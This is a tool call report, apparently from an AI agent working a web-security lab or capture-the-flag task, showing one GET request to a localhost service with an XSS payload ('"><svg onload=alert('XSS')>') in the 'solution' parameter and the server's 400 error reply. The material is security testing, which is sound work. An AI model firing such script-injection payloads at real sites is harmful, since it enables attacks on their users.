# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-4-2
- **Identifier**: try_get_param_and_alt_endpoint
- **Call ID**: 3JFfYTFgXM3jl5MroJ3Wt84zeaW

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32850/page?solution="><svg onload=alert('XSS')>
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32850/page?solution="><svg onload=alert('XSS')>)
[info] request packet (211 bytes):
GET /page?solution="><svg onload=alert('XSS')> HTTP/1.1
Host: 127.0.0.1:32850
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32850 is open
[info] dns: 182ns, connect: 314.191µs, server: 1.986732ms, total: 4.193449ms
[info] response: <head> (body size: 0)
[info] request packet [size:211] saved to /home/djx/yakit-projects/temp/http-request-49899622.txt
[info] response packet [size:292] saved to /home/djx/yakit-projects/temp/http-response-2854539007.txt
[info] response packet (292 bytes):
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ('GET /page?solution="&gt;&lt;svg onload=alert(\'XSS\')&gt; HTTP/1.1').
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>


``````````

## STDERR

(empty)
